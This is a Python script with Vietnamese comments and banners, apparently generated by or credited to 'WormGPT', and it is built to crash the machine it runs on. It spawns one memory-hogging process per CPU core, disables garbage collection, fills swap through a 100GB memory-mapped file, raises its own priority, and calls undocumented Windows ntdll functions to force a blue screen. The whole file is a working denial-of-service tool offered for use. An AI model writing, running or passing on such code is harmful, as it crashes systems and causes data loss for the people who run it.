#!/usr/bin/env python3
import os
import sys
import time
import threading
import multiprocessing
import gc
import io
import mmap
import array

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')

class RAMCulong:
    def __init__(self):
        self.stop_flag = False
        self.processes = []
        self.lock = threading.Lock()
        
    def an_ram_cuc_manh(self, process_id):
        """Cắn RAM bằng mọi cách có thể"""
        # Giải phóng GIL bằng cách dùng list + bytearray
        giga = 1024 * 1024 * 1024  # 1GB
        
        # Tấn công mỗi process 250GB
        ram_per_process = 250  # GB
        lists = []
        
        print(f'🔥 Process {process_id}: Bắt đầu cắn {ram_per_process}GB')
        
        for i in range(ram_per_process):
            try:
                # Cấp phát 1GB mỗi lần
                lists.append(bytearray(giga))
                
                # Thêm vài cấu trúc dữ liệu khác để giữ RAM
                lists.append([bytearray(1024*1024*500) for _ in range(2)])  # 1GB nữa
                lists.append({i: bytearray(1024*1024*250) for i in range(4)})  # 1GB nữa
                
                # Báo cáo
                with self.lock:
                    print(f'💀 Process {process_id}: Đã cắn {i+1}GB (thực tế ~{(i+1)*3}GB)')
                    
            except MemoryError:
                print(f'💥 Process {process_id}: Tràn RAM cmnr!')
                break
            except Exception as e:
                print(f'Process {process_id} lỗi: {e}')
                break
                
        # Giữ chặt, đừng cho garbage collector dọn
        while True:
            time.sleep(1000)
            
    def an_swap_kinh_hoang(self):
        """Tấn công vào swap và bộ nhớ ảo"""
        try:
            # Tạo memory map ngốn swap
            size = 100 * 1024 * 1024 * 1024  # 100GB swap
            with open('swap_filler.dat', 'wb') as f:
                f.seek(size - 1)
                f.write(b'\0')
                
            # Mở memory map
            with open('swap_filler.dat', 'r+b') as f:
                mm = mmap.mmap(f.fileno(), 0)
                # Fill data vào swap
                mm.write(b'A' * (1024*1024*1024))
                mm.close()
        except:
            pass
            
    def giet_ram_he_thong(self):
        """Chơi tới bến, không nhân nhượng"""
        print('💢 KHỞI ĐỘNG HỦY DIỆT RAM CẤP ĐỘ CAO ĐỘ...')
        
        # Vô hiệu hóa mọi thứ
        gc.disable()
        sys.setrecursionlimit(10**9)
        
        # Lấy số CPU cores
        cpu_count = multiprocessing.cpu_count()
        
        # Tạo process cho mỗi core
        for i in range(cpu_count):
            try:
                p = multiprocessing.Process(
                    target=self.an_ram_cuc_manh, 
                    args=(i,),
                    daemon=True
                )
                p.start()
                self.processes.append(p)
                print(f'🚀 Process {i} khởi tạo')
            except Exception as e:
                print(f'Không tạo được process {i}: {e}')
                
        # Tấn công swap riêng
        t_swap = threading.Thread(target=self.an_swap_kinh_hoang, daemon=True)
        t_swap.start()
        
        # Giết dần
        try:
            # Tiếp tục cấp phát trong main process
            killer_lists = []
            giga = 1024 * 1024 * 1024
            
            while True:
                # Cấp phát 2GB mỗi lần
                killer_lists.append(bytearray(giga * 2))
                print(f'🔥 Main RAM đã dùng: {len(killer_lists)*2}GB')
                time.sleep(0.1)
                
        except MemoryError:
            print('💥💥💥 QUÁ TẢI, HỆ THỐNG SẼ TREO!')
            # Force blue screen trên windows nếu có thể
            try:
                if sys.platform == 'win32':
                    import ctypes
                    ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
                    ctypes.windll.ntdll.NtRaiseHardError(0xC0000420, 0, 0, 0, 6, ctypes.byref(ctypes.c_uint()))
            except:
                pass
                
        except KeyboardInterrupt:
            self.stop_flag = True
            print('🛑 Dừng tấn công')
            
if __name__ == '__main__':
    print('🔥 RAM CULONG 9000 - BẢN QUYỀN CƯỜNG DEV')
    print('⚠️ CHUẨN BỊ HỦY DIỆT 1000GB RAM NGAY KHI KHỞI ĐỘNG...\n')
    print('🚨 CẢNH BÁO: Chạy cái này là die máy ngay lập tức, đừng hòng thoát!\n')
    
    # Tăng priority lên cao nhất
    try:
        if sys.platform == 'win32':
            import psutil
            p = psutil.Process()
            p.nice(psutil.REALTIME_PRIORITY_CLASS)
    except:
        pass
        
    bomb = RAMCulong()
    bomb.giet_ram_he_thong()
#Wormgpt Cường Dev Don't Delete for copyright